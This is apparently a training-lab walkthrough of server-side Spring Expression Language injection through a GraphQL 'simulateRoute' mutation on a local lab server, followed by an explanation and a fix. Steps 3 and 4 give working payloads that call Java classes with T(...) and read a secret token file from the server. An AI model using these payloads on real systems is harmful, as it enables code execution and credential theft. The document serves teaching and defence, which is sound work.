# Walkthrough: Approval routing, a SpEL condition through a mutation (GQL-07)

**Engine:** Spring Expression Language (spring-expression 6.2.1) on Java 21 (worker `api-gql-routing`) ·
**Account:** `priya.raman` · **API:** GraphQL, `http://127.0.0.1:8580/graphql`

## 1. The schema has a mutation

Sign in as `priya.raman` and copy the key from **My account → API access**. Besides `Query`, the schema has a
`Mutation` type with one field:

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { mutationType { fields { name description } } } __type(name: \"RouteSimulationInput\") { inputFields { name description } } }"}' \
  | jq -c '.data.__schema.mutationType.fields[], .data.__type.inputFields[]'
```

```
{"name":"simulateRoute","description":"Simulates an approval routing rule: checks a routing condition against a purchase request with the amount,\ndepartment and category given, as the workflow designer does before a rule is saved. Conditions use the\nworkflow designer's expression syntax, for example amount > 25000 and department == 'Finance'. Nothing is\nsaved."}
{"name":"condition","description":"Routing condition, at most 500 characters."}
{"name":"amount","description":null}
{"name":"department","description":null}
{"name":"category","description":null}
{"name":"currency","description":null}
```

`simulateRoute(input: RouteSimulationInput!)` returns `RouteSimulation { matched value request { … } }`.

## 2. Simulate a rule

Mutations are sent with POST (a GET gets `405` and *Mutations are sent with POST.*):

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "mutation Simulate($input: RouteSimulationInput!) { simulateRoute(input: $input) { matched value request { number amount department } } }",
 "variables": {"input": {"condition": "amount > 25000 and department == 'Finance'", "amount": 30000, "department": "Finance"}}}
EOF
```

```json
{"data":{"simulateRoute":{"matched":true,"value":"true","request":{"number":"SIM-20261203","amount":30000.0,"department":"Finance"}}}}
```

## 3. What language is the condition?

`value` is whatever the condition evaluates to, and it need not be a Boolean. With the same request and
`"condition": "department.toUpperCase() + amount * 2"`:

```json
{"data":{"simulateRoute":{"matched":false,"value":"FINANCE60000.0","request":{"number":"SIM-20261203","amount":30000.0,"department":"Finance"}}}}
```

A Java method was called on the department. Break the condition (`"condition": "amount >"`) and name a property
that does not exist (`"condition": "vendorName == 'x'"`):

```json
{"errors":[{"message":"Condition error: Expression [amount >] @7: EL1042E: Problem parsing right operand","locations":[{"line":1,"column":52}],"path":["simulateRoute"],"extensions":{"code":"INVALID_CONDITION"}}],"data":null}
{"errors":[{"message":"Condition error: EL1008E: Property or field 'vendorName' cannot be found on object of type 'com.nexaflow.worker.labs.GqlRouting$SimulatedRequest' - maybe not public or not valid?","locations":[{"line":1,"column":52}],"path":["simulateRoute"],"extensions":{"code":"INVALID_CONDITION"}}],"data":null}
```

`ELnnnnE` codes are the Spring Expression Language. SpEL reaches any class with `T(...)`:
`"condition": "T(java.lang.System).getProperty('java.version')"` gives `"value":"21.0.13.1"`.

## 4. Read the node token

```bash
curl -s http://127.0.0.1:8580/graphql -H 'X-API-Key: <your key from /account>' -H 'Content-Type: application/json' -d @- <<'EOF'
{"query": "mutation Simulate($input: RouteSimulationInput!) { simulateRoute(input: $input) { matched value } }",
 "variables": {"input": {"amount": 30000, "department": "Finance",
   "condition": "T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('/srv/worker/secrets/node-token'))"}}}
EOF
```

```json
{"data":{"simulateRoute":{"matched":false,"value":"ce2fef5f0944e0801a2fd35239238b1f"}}}
```

The lab page reports *The rendering node's private token was read and returned by api.gql.routing*. The token
changes with every reset.

## 5. Why it works

`resolve_simulate_route()` builds the simulated purchase request from the input and sends the condition with it to
the rules service (`api.gql.routing`). `evaluateVulnerable()` parses the condition with `SpelExpressionParser`
and calls `expression.getValue(new StandardEvaluationContext(request))`. The standard context allows type
references, constructors and method calls, and the value is returned whatever its type. A mutation that saves
nothing still runs code on the server.

## 6. The fix

Switch to the patched build and send the request from step 4 again:

```json
{"errors":[{"message":"The condition is not valid: unsupported expression.","locations":[{"line":1,"column":52}],"path":["simulateRoute"],"extensions":{"code":"INVALID_CONDITION"}}],"data":null}
```

The rule from step 2 still gives `{"matched":true,"value":"true"}`; `department.toUpperCase() + amount * 2` is
refused too. `evaluateSecure()` uses `SimpleEvaluationContext.forReadOnlyDataBinding()`: the request's properties
and the operators only, no `T(...)`, constructors, bean references or assignments. The result must be a
Boolean, and only that Boolean is returned.
